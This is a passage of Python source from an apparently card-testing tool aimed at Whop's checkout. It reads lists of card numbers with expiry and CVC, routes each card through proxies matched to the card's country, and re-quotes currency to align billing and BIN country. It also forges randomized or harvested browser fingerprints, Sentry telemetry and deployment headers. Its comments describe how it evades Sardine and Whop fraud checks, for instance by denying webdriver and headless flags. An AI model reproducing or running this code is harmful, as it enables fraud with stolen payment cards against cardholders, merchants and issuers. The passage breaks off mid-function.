    'ID': {'timezone': 'Asia/Jakarta',        'tz_east_min':  420, 'language': 'id-ID'},
    'PH': {'timezone': 'Asia/Manila',         'tz_east_min':  480, 'language': 'en-PH'},
    'HK': {'timezone': 'Asia/Hong_Kong',      'tz_east_min':  480, 'language': 'zh-HK'},
    'RU': {'timezone': 'Europe/Moscow',       'tz_east_min':  180, 'language': 'ru-RU'},
    'UA': {'timezone': 'Europe/Kyiv',         'tz_east_min':  120, 'language': 'uk-UA'},
    'SA': {'timezone': 'Asia/Riyadh',         'tz_east_min':  180, 'language': 'ar-SA'},
    'IL': {'timezone': 'Asia/Jerusalem',      'tz_east_min':  120, 'language': 'he-IL'},
    'PK': {'timezone': 'Asia/Karachi',        'tz_east_min':  300, 'language': 'en-PK'},
    'BD': {'timezone': 'Asia/Dhaka',          'tz_east_min':  360, 'language': 'bn-BD'},
}

# A checkout session is priced in the buyer-IP locale's currency, and the
# currency is the only geo hint the session carries (there is no `country`
# field since the 2026-11 REST cut-over). Billing country must agree with it or
# the pre-flight risk check rejects before the PSP. First matching entry wins,
# so the ambiguous currencies (USD in particular) map to their biggest market.
CURRENCY_COUNTRY = {
    'USD': 'US', 'GBP': 'GB', 'EUR': 'DE', 'INR': 'IN', 'CAD': 'CA',
    'AUD': 'AU', 'NZD': 'NZ', 'BRL': 'BR', 'MXN': 'MX', 'ARS': 'AR',
    'CLP': 'CL', 'COP': 'CO', 'PEN': 'PE', 'PLN': 'PL', 'CHF': 'CH',
    'SEK': 'SE', 'NOK': 'NO', 'DKK': 'DK', 'CZK': 'CZ', 'HUF': 'HU',
    'RON': 'RO', 'BGN': 'BG', 'TRY': 'TR', 'UAH': 'UA', 'ILS': 'IL',
    'AED': 'AE', 'SAR': 'SA', 'QAR': 'QA', 'KWD': 'KW', 'ZAR': 'ZA',
    'NGN': 'NG', 'KES': 'KE', 'EGP': 'EG', 'SGD': 'SG', 'HKD': 'HK',
    'TWD': 'TW', 'KRW': 'KR', 'THB': 'TH', 'PHP': 'PH', 'IDR': 'ID',
    'MYR': 'MY', 'VND': 'VN', 'PKR': 'PK', 'BDT': 'BD', 'LKR': 'LK',
    'JPY': 'JP', 'CNY': 'CN', 'RUB': 'RU',
}

# Reverse map — the currency a card's home country bills in. Used to re-quote a
# session into the CARD's currency: the session currency comes from the request
# IP, so a datacenter egress (or the VPS country) otherwise forces INR billing
# and an Indian address onto a US card, which is an AVS/geo mismatch the issuer
# scores. Re-quoting keeps currency, billing country and BIN country in one
# story; it is only possible when the seller offers the currency
# (session.available_currencies), which the caller checks.
COUNTRY_CURRENCY = {}
for _cur, _ctry in CURRENCY_COUNTRY.items():
    COUNTRY_CURRENCY.setdefault(_ctry, _cur)


def currency_for_country(country):
    return COUNTRY_CURRENCY.get((country or '').upper())


# Realistic Chrome/Windows fingerprint pools — sampled fresh on every run
# so each attempt looks like a different real customer.
SCREEN_PROFILES = [
    # (screen_w, screen_h, avail_h, dpr) — avail_w == screen_w on Windows
    (1920, 1080, 1032, 1.00),
    (1920, 1080, 1032, 1.25),
    (1536, 864, 816, 1.25),
    (1366, 768, 728, 1.00),
    (2560, 1440, 1392, 1.50),
    (1440, 900, 860, 1.00),
    (1600, 900, 852, 1.00),
    (1680, 1050, 1002, 1.00),
]
# Chrome buckets navigator.deviceMemory to {0.25, 0.5, 1, 2, 4, 8} — caps at 8.
DEVICE_MEMORY_POOL = [4, 8, 8, 8]
HARDWARE_CONCURRENCY_POOL = [4, 6, 8, 8, 12, 12, 16]
# Real WebGL vendor/renderer strings Chrome exposes on Windows via ANGLE.
GPU_POOL = [
    ('Google Inc. (Intel)',  'ANGLE (Intel, Intel(R) UHD Graphics (0x00004628) Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (Intel)',  'ANGLE (Intel, Intel(R) Iris(R) Xe Graphics (0x00009A49) Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (Intel)',  'ANGLE (Intel, Intel(R) HD Graphics 620 (0x00005916) Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (NVIDIA)', 'ANGLE (NVIDIA, NVIDIA GeForce GTX 1650 Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (NVIDIA)', 'ANGLE (NVIDIA, NVIDIA GeForce RTX 3060 Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (NVIDIA)', 'ANGLE (NVIDIA, NVIDIA GeForce RTX 4060 Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (AMD)',    'ANGLE (AMD, AMD Radeon RX 6600 Direct3D11 vs_5_0 ps_5_0, D3D11)'),
    ('Google Inc. (AMD)',    'ANGLE (AMD, AMD Radeon(TM) Graphics Direct3D11 vs_5_0 ps_5_0, D3D11)'),
]
# Phone screens (portrait) — avail == screen on Android Chrome.
MOBILE_SCREEN_PROFILES = [
    # (screen_w, screen_h, avail_h, dpr)
    (412, 915, 915, 2.625),   # Pixel 7/8
    (360, 800, 800, 3.00),    # Galaxy S-series
    (393, 873, 873, 2.75),    # Pixel 5
    (384, 854, 854, 2.8125),  # Pixel 6
]
# WebGL vendor/renderer strings Chrome exposes on Android (OpenGL ES).
MOBILE_GPU_POOL = [
    ('Qualcomm', 'ANGLE (Qualcomm, Adreno (TM) 740, OpenGL ES 3.2)'),
    ('Qualcomm', 'ANGLE (Qualcomm, Adreno (TM) 730, OpenGL ES 3.2)'),
    ('Qualcomm', 'ANGLE (Qualcomm, Adreno (TM) 650, OpenGL ES 3.2)'),
    ('ARM',      'ANGLE (ARM, Mali-G715, OpenGL ES 3.2)'),
    ('ARM',      'ANGLE (ARM, Mali-G610 MC6, OpenGL ES 3.2)'),
]


def generate_identity():
    """Fresh randomized fingerprint per run — each attempt looks like a
    different real customer, but every field agrees within one run.
    Randomly samples a device class: ~60% laptop (Chrome/Windows),
    ~40% mobile (Chrome/Android).

    ponytail: when a REAL GPU profile was harvested (sardine_device.playwright
    harvester — see sardine_device.py), desktop identities use the actual
    GPU/renderer + hardware_concurrency + device_memory + screen + canvas
    pixels + font list from that machine. Those signals (webgl params,
    canvasHash, webglImageHash, fonts) are exactly what Sardine cross-checks
    against its GPU model database; a plausible-but-fake renderer string
    paired with renderer-inconsistent params is itself a synthetic-GL tell.
    The harvested identity class stays desktop (the harvester IS a desktop
    machine); mobile keeps the static pools."""
    is_mobile = random.random() < 0.40
    prof = None
    if not is_mobile:
        try:
            import sardine_device
            prof = sardine_device.get_device_profile()
        except Exception:
            prof = None
    if is_mobile:
        screen_w, screen_h, avail_h, dpr = random.choice(MOBILE_SCREEN_PROFILES)
        # Mobile viewport is full-width; height shrinks by browser chrome.
        inner_w = screen_w
        inner_h = avail_h - random.randint(80, 160)
        vendor, renderer = random.choice(MOBILE_GPU_POOL)
        user_agent = MOBILE_UA
        sec_ch_ua_platform = MOBILE_SEC_CH_UA_PLATFORM
        ua_platform = 'Android'
        js_platform = 'Linux armv81'
        max_touch = 5
        color_depth = 32
        hw_concurrency = random.choice(HARDWARE_CONCURRENCY_POOL)
        device_memory = random.choice(DEVICE_MEMORY_POOL)
        fonts = None
    elif prof:
        # Real desktop machine profile — every GPU-derived field comes from
        # the harvester so the payload's renderer/params/canvas/fonts all
        # agree with each other AND with a GPU Sardine's model DB knows.
        webgl = prof.get('webgl') or {}
        screen_w = (prof.get('screen') or {}).get('w') or 1920
        screen_h = (prof.get('screen') or {}).get('h') or 1080
        avail_w = (prof.get('screen') or {}).get('aw') or screen_w
        avail_h = (prof.get('screen') or {}).get('ah') or screen_h - 48
        dpr = (prof.get('screen') or {}).get('dpr') or 1.0
        inner_w = screen_w - random.randint(0, 40)
        inner_h = avail_h - random.randint(120, 220)
        vendor = webgl.get('vendorUnmasked') or (GPU_POOL[0][0])
        renderer = webgl.get('rendererUnmasked') or (GPU_POOL[0][1])
        user_agent = CHROME_UA
        sec_ch_ua_platform = SEC_CH_UA_PLATFORM
        ua_platform = 'Windows'
        js_platform = 'Win32'
        max_touch = 0
        color_depth = (prof.get('screen') or {}).get('cd') or 24
        hw_concurrency = prof.get('hardwareConcurrency') or random.choice(HARDWARE_CONCURRENCY_POOL)
        device_memory = prof.get('deviceMemory') or random.choice(DEVICE_MEMORY_POOL)
        fonts = prof.get('fonts') or None
    else:
        screen_w, screen_h, avail_h, dpr = random.choice(SCREEN_PROFILES)
        # Inner size is smaller than the screen by browser chrome (address
        # bar, bookmarks, tabs, scrollbar). Realistic real-world variance.
        inner_w = screen_w - random.randint(0, 40)
        inner_h = avail_h - random.randint(120, 220)
        vendor, renderer = random.choice(GPU_POOL)
        user_agent = CHROME_UA
        sec_ch_ua_platform = SEC_CH_UA_PLATFORM
        ua_platform = 'Windows'
        js_platform = 'Win32'
        max_touch = 0
        color_depth = 32 if random.random() < 0.15 else 24
        hw_concurrency = random.choice(HARDWARE_CONCURRENCY_POOL)
        device_memory = random.choice(DEVICE_MEMORY_POOL)
        fonts = None
    return {
        'user_agent': user_agent,
        'sec_ch_ua': SEC_CH_UA,
        'sec_ch_ua_platform': sec_ch_ua_platform,
        'is_mobile': is_mobile,
        'sec_ch_ua_mobile': '?1' if is_mobile else '?0',
        'ua_platform': ua_platform,
        'platform': js_platform,
        'max_touch_points': max_touch,
        'screen_width': screen_w,
        'screen_height': screen_h,
        'screen_avail_width': (avail_w if (prof and not is_mobile) else screen_w),
        'screen_avail_height': avail_h,
        'inner_width': inner_w,
        'inner_height': inner_h,
        'device_pixel_ratio': dpr,
        'color_depth': color_depth,
        'hardware_concurrency': hw_concurrency,
        'device_memory_gb': device_memory,
        'webgl_vendor': vendor,
        'webgl_renderer': renderer,
        # harvested device signals (None on mobile / when no harvester)
        'device_profile': prof,
        'fonts': fonts,
        'canvas_winding': (prof or {}).get('canvasWinding'),
        'anonymous_id': str(uuid.uuid4()),
        # k001 DNS-probe token — generated once per identity so the payload
        # entry and the d.sardine.ai resolution always agree.
        'sardine_dns_token': _sardine_dns_token({'is_mobile': is_mobile}),
    }


def build_bt_device_payload(identity, timezone, languages):
    """Fresh device-info matching the pinned identity + billing timezone."""
    payload = {
        'uaBrands': [
            {'brand': 'Not-A.Brand',   'version': '99'},
            {'brand': 'Google Chrome', 'version': CHROME_MAJOR},
            {'brand': 'Chromium',      'version': CHROME_MAJOR},
        ],
        'uaMobile': identity['is_mobile'],
        'uaPlatform': identity['ua_platform'],
        'languages': languages,
        'timeZone': timezone,
        'cookiesEnabled': True,
        'localStorageEnabled': True,
        'sessionStorageEnabled': True,
        'platform': identity['platform'],
        'hardwareConcurrency': identity['hardware_concurrency'],
        'deviceMemoryGb': identity['device_memory_gb'],
        'screenWidth': identity['screen_width'],
        'screenHeight': identity['screen_height'],
        'screenAvailWidth': identity['screen_avail_width'],
        'screenAvailHeight': identity['screen_avail_height'],
        'innerWidth': identity['inner_width'],
        'innerHeight': identity['inner_height'],
        'devicePixelRatio': identity['device_pixel_ratio'],
        'maxTouchPoints': identity['max_touch_points'],
        'network': {},
        'plugins': [
            'PDF Viewer', 'Chrome PDF Viewer', 'Chromium PDF Viewer',
            'Microsoft Edge PDF Viewer', 'WebKit built-in PDF',
        ],
        'mimeTypes': ['application/pdf', 'text/pdf'],
        'webdriver': False,
        'suspectedHeadless': False,
        'webglVendor': identity['webgl_vendor'],
        'webglRenderer': identity['webgl_renderer'],
    }
    return payload


def build_bt_device_info(identity, timezone, languages):
    """The device-info header value: base64 of the JSON (the SDK does
    btoa(JSON.stringify(deviceInfo)))."""
    payload = build_bt_device_payload(identity, timezone, languages)
    raw = json.dumps(payload, separators=(',', ':')).encode()
    return base64.b64encode(raw).decode()


# The card form's device collector bitmaps a font probe into `fonts` — index
# is the bit position, so a real machine shows the fonts it actually has.
_FONT_PROBE = (
    'Arial', 'Arial Black', 'Arial Narrow', 'Calibri', 'Cambria', 'Candara',
    'Comic Sans MS', 'Consolas', 'Courier', 'Courier New', 'Georgia', 'Impact',
    'Lucida Console', 'Microsoft Sans Serif', 'Palatino Linotype', 'Segoe UI',
    'Tahoma', 'Times New Roman', 'Trebuchet MS', 'Verdana', 'Segoe UI Light',
    'Segoe UI Semibold', 'Segoe UI Emoji', 'Lucida Sans Unicode',
    'Franklin Gothic Medium', 'Garamond', 'Century Gothic', 'MS Gothic',
    'MS PGothic', 'SimSun', 'Nimbus Mono PS', 'Ubuntu Mono', 'Cantarell',
    'Noto Sans',
)

# Math fingerprint — `Math` method results are engine-deterministic, so a
# Chrome payload carries these exact values. Kept as one string like the
# collector ships it.
_DEVICE_MATH = (
    '-1.4214488238747245;1.1752011936438014;1.7182818284590453;'
    '1.4645918875615231;2.3978952727983707;0.5493061443340549;'
    '1.9275814160560206e-50;-0.8390715290095377;709.889355822726'
)

# WebGL parameter vector, in the order the collector's own `h[]` table reads it:
# MAX_TEXTURE_SIZE;MAX_RENDERBUFFER_SIZE;MAX_CUBE_MAP_TEXTURE_SIZE;
# MAX_VIEWPORT_DIMS;MAX_VERTEX_ATTRIBS;MAX_VERTEX_UNIFORM_VECTORS;
# MAX_FRAGMENT_UNIFORM_VECTORS;MAX_VARYING_VECTORS;
# MAX_COMBINED_TEXTURE_IMAGE_UNITS;MAX_TEXTURE_IMAGE_UNITS;
# MAX_VERTEX_TEXTURE_IMAGE_UNITS;ALIASED_LINE_WIDTH_RANGE;
# ALIASED_POINT_SIZE_RANGE — then the HIGH_FLOAT shader-precision triplet
# (precision/rangeMin/rangeMax). Any other order or field set is a tell.
_WEBGL_PARAMS = (
    '16384;16384;16384;32767/32767;16;4096;1024;30;32;16;16;1/1;1/1024;23/127/127'
)

# Persisted `_whop_device` value. The collector mints a UUID once, keeps it in
# localStorage and reports `stored_id_source: existing` on every later visit; a
# per-run id instead reads as a brand-new device on every payment.
_DEVICE_STORE = os.path.join(
    os.environ.get('WP_DATA_DIR')
    or ('/data' if os.path.isdir('/data') else os.path.dirname(__file__)),
    'whop_device.json')


def _persisted_device_id(key=None):
    """(id, source) — reuses the stored device id, minting one on first use.

    `key` scopes the id to one device context (uid + proxy), because the
    collector keeps its id in a browser profile's localStorage: two buyers
    coming from different proxies but sharing ONE stored id is the
    multi-account tell the audit flagged (one global id across all users).

    Store format: {'ids': {key: uuid}, 'stored_id': <legacy global>}.
    Without a key the legacy global id is used (unchanged behaviour for
    callers that don't pass one)."""
    store = {}
    try:
        with open(_DEVICE_STORE, encoding='utf-8') as fh:
            store = json.load(fh) or {}
    except Exception:
        store = {}
    if not key:
        stored = store.get('stored_id')
        if isinstance(stored, str) and re.fullmatch(
                r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}',
                stored):
            return stored, 'existing'
        minted = str(uuid.uuid4())
        try:
            with open(_DEVICE_STORE, 'w', encoding='utf-8') as fh:
                json.dump({**store, 'stored_id': minted}, fh)
        except Exception:
            pass
        return minted, 'minted'
    ids = store.get('ids') or {}
    existing = ids.get(key)
    if isinstance(existing, str) and re.fullmatch(
            r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}',
            existing):
        return existing, 'existing'
    minted = str(uuid.uuid4())
    ids[key] = minted
    try:
        with open(_DEVICE_STORE, 'w', encoding='utf-8') as fh:
            json.dump({**store, 'ids': ids}, fh)
    except Exception:
        pass
    return minted, 'minted'


def _persisted_anonymous_id(key=None):
    """Stable per-device-context anonymous id (Segment ajs_anonymous_id /
    whop_anonymous_id cookie). Same scoping rationale as
    _persisted_device_id: a per-run UUID makes every visit a brand-new
    visitor, which contradicts the reused stored device id."""
    store = {}
    try:
        with open(_DEVICE_STORE, encoding='utf-8') as fh:
            store = json.load(fh) or {}
    except Exception:
        store = {}
    if key:
        existing = (store.get('anonymous_ids') or {}).get(key)
    else:
        existing = store.get('legacy_anonymous_id')
    if isinstance(existing, str) and re.fullmatch(
            r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}',
            existing):
        return existing
    minted = str(uuid.uuid4())
    if key:
        ids = (store.get('anonymous_ids') or {})
        ids[key] = minted
        store['anonymous_ids'] = ids
    else:
        store['legacy_anonymous_id'] = minted
    try:
        with open(_DEVICE_STORE, 'w', encoding='utf-8') as fh:
            json.dump(store, fh)
    except Exception:
        pass
    return minted



def build_device_fingerprint(identity, timezone, tz_offset, languages, language):
    """`whop_device_v1` + `network_v1` blocks of the card `browser_info`.

    The real form builds these from live probes; every field below is derived
    from the same identity the headers/TLS already advertise, so the payload
    cannot contradict itself. Values the environment can't produce (STUN
    reflexive candidates, voice/audio hashes) are left at plausible constants
    rather than omitted — an absent sub-block is itself a tell.
    """
    prof = identity.get('device_profile') or {}
    webgl = prof.get('webgl') or {}
    fonts = identity.get('fonts') or []
    stored_id, stored_source = _persisted_device_id(identity.get('device_key'))
    # Harvested font list → bitmap. Without a harvest, a per-run hash keeps
    # the bitmap stable, plausible and not all-present.
    if fonts:
        bitmap = ''.join('1' if f in fonts else '0' for f in _FONT_PROBE)
    else:
        bits = hashlib.sha256(
            (identity.get('anonymous_id') or '').encode()).hexdigest()
        bitmap = ''.join('1' if int(c, 16) < 11 else '0' for c in bits*3)[
            :len(_FONT_PROBE)]
    canvas_raw = prof.get('canvasDataURL') or identity.get('anonymous_id') or ''
    params = (webgl.get('parameters') or {})
    precision = webgl.get('shaderPrecision') or [23, 127, 127]
    if isinstance(precision, dict):
        precision = [precision.get('precision') or 23,
                     precision.get('rangeMin') or 127,
                     precision.get('rangeMax') or 127]
    if prof:
        webgl_params = ';'.join([
            str(params.get('MAX_TEXTURE_SIZE') or 16384),
            str(params.get('MAX_RENDERBUFFER_SIZE') or 16384),
            str(params.get('MAX_CUBE_MAP_TEXTURE_SIZE') or 16384),
            '/'.join(str(v) for v in (params.get('MAX_VIEWPORT_DIMS') or [32767, 32767])),
            str(params.get('MAX_VERTEX_ATTRIBS') or 16),
            str(params.get('MAX_VERTEX_UNIFORM_VECTORS') or 4096),
            str(params.get('MAX_FRAGMENT_UNIFORM_VECTORS') or 1024),
            str(params.get('MAX_VARYING_VECTORS') or 30),
            str(params.get('MAX_COMBINED_TEXTURE_IMAGE_UNITS') or 32),
            str(params.get('MAX_TEXTURE_IMAGE_UNITS') or 16),
            str(params.get('MAX_VERTEX_TEXTURE_IMAGE_UNITS') or 16),
            '/'.join(str(v) for v in (params.get('ALIASED_LINE_WIDTH_RANGE') or [1, 1])),
            '/'.join(str(v) for v in (params.get('ALIASED_POINT_SIZE_RANGE') or [1, 1024])),
            '/'.join(str(v) for v in precision),
        ])
    else:
        webgl_params = _WEBGL_PARAMS
    components = {
        'platform': identity['platform'],
        'hardware_concurrency': identity['hardware_concurrency'],
        'device_memory': identity['device_memory_gb'],
        'max_touch_points': identity['max_touch_points'],
        'screen': f"{identity['screen_width']}x{identity['screen_height']}",
        'color_depth': identity['color_depth'],
        'pixel_ratio': identity['device_pixel_ratio'],
        'timezone': timezone,
        'timezone_offset': tz_offset,
        'languages': ','.join(languages),
        'intl': (f'{language}|gregory|latn|{language.split("-")[0]}|latn'),
        'math': _DEVICE_MATH,
        'fonts': bitmap,
        'webgl_vendor': identity['webgl_vendor'],
        'webgl_renderer': identity['webgl_renderer'],
        'webgl_params': webgl_params,
        'webgl_extensions': (f'{len(webgl.get("extensions") or []) or 35}:'
                             f'{hashlib.sha256(canvas_raw.encode()).hexdigest()[:16]}'),
        'canvas': hashlib.sha256(
            (canvas_raw + 'canvas').encode()).hexdigest()[:16],
        'ua_arch': 'arm' if identity['is_mobile'] else 'x86',
        'ua_bitness': '32' if identity['is_mobile'] else '64',
        'ua_platform_version': '10.0.0' if identity['is_mobile'] else '19.0.0',
        'ua_full_version': (f'Not-A.Brand/99.0.0.0,Google Chrome/{CHROME_FULL},'
                            f'Chromium/{CHROME_FULL}'),
        'ua_wow64': 0,
        # `<voice count>:<hash of the sorted name|lang list>` — the count is the
        # leading field, so it has to be a plausible small number, not two hex
        # chars. Derived from the same per-identity hash so it is stable.
        'voices': (f'{int(hashlib.sha256(canvas_raw.encode()).hexdigest()[2], 16) % 4 + 2}'
                   f':{hashlib.sha256(canvas_raw.encode()).hexdigest()[:16]}'),
        'audio': f'{random.uniform(120, 130):.6f}',
        'media_devices': 'a2v2o2' if identity['is_mobile'] else 'a1v1o1',
    }
    device = {
        'version': 1,
        'collector': 'web',
        'collector_version': 2,
        'status': 'complete',
        # The collector keeps this id in localStorage across visits, so it is
        # persisted here too — a per-run UUID marks every payment a new device.
        'stored_id': stored_id,
        'stored_id_source': stored_source,
        'components': components,
        'elapsed_ms': random.randint(5000, 9000),
    }
    return device


def new_trace_id():
    return secrets.token_hex(16)


def new_span_id():
    return secrets.token_hex(8)


def build_telemetry_headers():
    """Fresh Sentry trace per request — the deployed client sends exactly these
    two headers (no `traceparent` / `tracestate` / `newrelic`, which the older
    bundle emitted; sending them is a build-mismatch tell).

    Key order and membership were verified against live `whop.com/api/*` XHRs
    (2026-11-16, _harvest_signals.py): the new bundle sends NO
    `sentry-transaction` key at all, inherits `sentry-sampled=false` from the
    server-side trace, and keeps `sentry-sample_rate=1`. The old
    `sentry-transaction=%2Fcheckout%2F%5Bsession_id%5D` belonged to the
    previous (Turbopack) route table and is itself a mismatch on the new app.
    """
    trace_id = new_trace_id()
    span_id = new_span_id()
    baggage = ','.join([
        'sentry-environment=production',
        f'sentry-release={_WHOP_BUILD}',
        'sentry-public_key=c6989961c9181cc2db941b290d874f29',
        f'sentry-trace_id={trace_id}',
        'sentry-org_id=1320754',
        'sentry-sampled=false',
        f'sentry-sample_rand={random.random():.17f}',
        'sentry-sample_rate=1',
    ])
    return {
        'baggage': baggage,
        'sentry-trace': f'{trace_id}-{span_id}-1',
    }


def js_tz_offset(tz_name, fallback_east_min):
    """JS getTimezoneOffset() — minutes WEST of UTC for the current moment in
    `tz_name`. DST-aware. A wrong value here is one of the triggers for the
    Whop "for security reasons we can't process" block."""
    global _TZDATA_REPAIR_ATTEMPTED
    try:
        secs = datetime.now(ZoneInfo(tz_name)).utcoffset().total_seconds()
        return str(int(-secs / 60))
    except Exception as first_err:
        # Most common cause on a fresh VPS / minimal Docker image: the
        # `tzdata` PyPI package isn't installed, so ZoneInfo can't resolve
        # any IANA name. Try a one-shot auto-install and retry. If it
        # still fails, raise — we'd rather abort the run than submit a
        # session with a guaranteed-wrong winter offset that the fraud
        # stack will flag.
        if not _TZDATA_REPAIR_ATTEMPTED:
            _TZDATA_REPAIR_ATTEMPTED = True
            try:
                import subprocess, sys as _sys
                subprocess.check_call(
                    [_sys.executable, '-m', 'pip', 'install', '-q', 'tzdata'],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    timeout=60,
                )
                # Re-import so the new zoneinfo data registers.
                from importlib import reload
                import zoneinfo as _zi
                try:
                    reload(_zi)
                except Exception:
                    pass
                secs = datetime.now(ZoneInfo(tz_name)).utcoffset().total_seconds()
                return str(int(-secs / 60))
            except Exception:
                pass
        raise RuntimeError(
            f"js_tz_offset: cannot resolve IANA timezone '{tz_name}' "
            f"(install tzdata or set COUNTRY_DEFAULTS correctly). "
            f"Original error: {first_err}"
        ) from first_err


def parse_checkout(raw):
    """Accept full URL or bare id, return the id/path segment.
    Supported link formats:
      - https://whop.com/checkout/plan_XXX/  → 'plan_XXX'
        (an ?a=<ref> affiliate param is preserved: 'plan_XXX?a=<ref>')
      - https://whop.com/checkout/plan_XXX/?session=chs_YYY
        → 'plan_XXX' (session param dropped — we create a fresh session)
      - bare plan id / session token         → as-is
      - saved checkout configurations (ch_…) → as-is (mounted directly)
      - product + affiliate links, e.g.
        https://whop.com/<company>/<product>?a=<ref>
        → kept as '<company>/<product>?a=<ref>' (full path + query; run_checkout
        mounts it through the API's `link` mode and keeps the ?a= affiliate ref
        so the attribution cookie is set)."""

    value = raw.strip()
    if '/checkout/' in value:
        rest = value.split('/checkout/', 1)[1]
        cid = rest.split('?')[0].rstrip('/').strip('/')
        # Preserve the affiliate ref (?a=...) — fetching the checkout page
        # with it sets the affiliate_code attribution cookie. Other query
        # params (including ?session=) are dropped — we always create a
        # fresh checkout session via POST /api/v1/checkout_sessions.
        m_a = re.search(r'[?&]a=([A-Za-z0-9_-]+)', rest)
        return f'{cid}?a={m_a.group(1)}' if m_a else cid
    m = re.search(r'whop\.com/(\S+)', value)
    if m:
        return m.group(1)
    return value.split('?')[0].rstrip('/').strip('/')


def parse_card(raw):
    parts = [p.strip() for p in raw.strip().split('|')]
    if len(parts) != 4:
        raise ValueError('Card must be in CC|MM|YY|CVC format')
    number, month, year, cvc = parts
    number = number.replace(' ', '')
    month_i = int(month)
    year_i = int(year)
    if year_i < 100:
        year_i += 2000
    if not luhn_valid(number):
        raise ValueError('Card number failed Luhn check')
    if not (1 <= month_i <= 12):
        raise ValueError('Card month must be 1-12')
    if year_i < datetime.now().year:
        raise ValueError('Card is expired')
    return number, month_i, year_i, cvc


def read_cards(path):
    """Read one CC|MM|YY|CVC card per line from a text file. Blank lines are
    skipped; malformed lines are skipped with a count. Returns a list of
    (raw_line, parsed_card) so results can be echoed back in the exact
    format the user supplied."""
    try:
        with open(path, 'r', encoding='utf-8') as f:
            lines = f.readlines()
    except OSError as exc:
        raise ValueError(f'cannot read card file: {exc}')

    cards, skipped = [], 0
    for line in lines:
        raw = line.strip()
        if not raw:
            continue
        try:
            cards.append((raw, parse_card(raw)))
        except ValueError:
            skipped += 1
    if not cards:
        raise ValueError(f'no valid CC|MM|YY|CVC lines found in {path}')
    if skipped:
        line_warn(f'{skipped} line(s) skipped — bad CC|MM|YY|CVC format')
    return cards


def extract_deployment_id(html):
    """Extract the Vercel deployment ID from the checkout page's embedded
    Next.js data. Whop includes this as a buildId / deploymentId in the
    RSC flight data or a <script> tag. Falls back to a known-good recent
    deployment ID if extraction fails (better to send a stale one than
    none at all — missing x-deployment-id is an immediate bot signal)."""
    # Try multiple patterns — Whop embeds the deployment ID in different
    # locations depending on the Next.js version
    for pattern in (
        r'"deploymentId"\s*:\s*"(dpl_[A-Za-z0-9]+)"',
        r'"buildId"\s*:\s*"(dpl_[A-Za-z0-9]+)"',
        r'deployment[_-]?id["\s:=]+["\']?(dpl_[A-Za-z0-9]+)',
        r'(dpl_[A-Za-z0-9]{20,})',
    ):
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    # Fallback: the deployment ID from the live capture (2026-07-15).
    # This will eventually go stale, but sending it is strictly better
    # than omitting the header entirely.
    return 'dpl_7DJhTmDUwYaqj3KNXpsdWj83762t'


def extract_session(html):
    """A /checkout/plan_XXX/ page mints a fresh checkout session on every load
    and embeds the session id + secret in the Next.js RSC flight data (quotes
    escaped as \\"). The plan id is NOT the session id — the /api/ calls must
    target the embedded session id. Returns (session_id, secret) or (None, None).
    """
    # Primary: the exact API location whop's own frontend is told to call.
    m = re.search(
        r'checkout/([A-Za-z0-9\-]{20,})/api/\?secret=(eyJhbGciOiJkaXI[A-Za-z0-9_\-\.]+)',
        html,
    )
    if m:
        return m.group(1), m.group(2)
    # Fallback: secret under its own key + first checkout session id on the page.
    secret_m = re.search(r'secret\\?"\s*:\s*\\?"(eyJhbGciOiJkaXI[A-Za-z0-9_\-\.]+)', html)
    id_m = re.search(r'checkout/([A-Za-z0-9\-]{20,})/', html)
    if secret_m and id_m:
        return id_m.group(1), secret_m.group(1)
    return None, None


def parse_proxy(raw):
    """Parse a proxy string in many common formats into a requests proxies dict
    ({'http': url, 'https': url}), or None if blank.

    Supported formats:
        host:port
        host:port:user:pass
        user:pass:host:port
        user:pass@host:port
        scheme://host:port
        scheme://host:port:user:pass
        scheme://user:pass@host:port
    Scheme defaults to http; http/https/socks5/socks5h/socks4 accepted
    (socks requires PySocks: pip install requests[socks]).
    """
    raw = (raw or '').strip()
    if not raw:
        return None

    scheme = 'http'
    rest = raw
    if '://' in rest:
        scheme, rest = rest.split('://', 1)
        scheme = scheme.lower()

    user = pw = None
    if '@' in rest:
        auth, endpoint = rest.rsplit('@', 1)
        user, pw = (auth.split(':', 1) + [''])[:2] if ':' in auth else (auth, '')
        hp = endpoint.split(':')
        if len(hp) != 2:
            raise ValueError(f'Bad proxy endpoint (want host:port): {endpoint}')
        host, port = hp
    else:
        parts = rest.split(':')
        if len(parts) == 2:
            host, port = parts
        elif len(parts) == 4:
            # host:port:user:pass  OR  user:pass:host:port — port is the numeric field.
            if parts[1].isdigit():
                host, port, user, pw = parts
            elif parts[3].isdigit():
                user, pw, host, port = parts
            else:
                raise ValueError(f'Cannot find numeric port in 4-part proxy: {raw}')
        else:
            raise ValueError(f'Unrecognized proxy format: {raw}')

    if not port.isdigit():
        raise ValueError(f'Proxy port is not numeric: {port}')

    cred = ''
    if user:
        cred = f'{quote(user, safe="")}:{quote(pw or "", safe="")}@'
    url = f'{scheme}://{cred}{host}:{port}'
    return {'http': url, 'https': url}


_PROXY_CHECK_CACHE = {}  # frozen proxies tuple -> (expiry_ts, (ip, country, error))
_PROXY_CHECK_TTL = 600  # 10 minutes — a proxy's egress IP can rotate


def check_proxy(proxies):
    """Fetch egress IP + country THROUGH the proxy so the user can confirm it
    works and matches the card country. Returns (ip, country, error)."""
    # ponytail: this runs at the head of every card and its answer cannot
    # change mid-run — a mass check was paying one proxy round-trip per card.
    try:
        cache_key = tuple(sorted((proxies or {}).items()))
    except Exception:
        cache_key = None
    if cache_key is not None:
        cached = _PROXY_CHECK_CACHE.get(cache_key)
        if cached and time.time() < cached[0]:
            return cached[1]
    try:
        r = requests.get('https://ipinfo.io/json', proxies=proxies, timeout=15)
        if r.status_code == 200:
            d = r.json()
            result = (d.get('ip'), (d.get('country') or '').upper() or None, None)
        else:
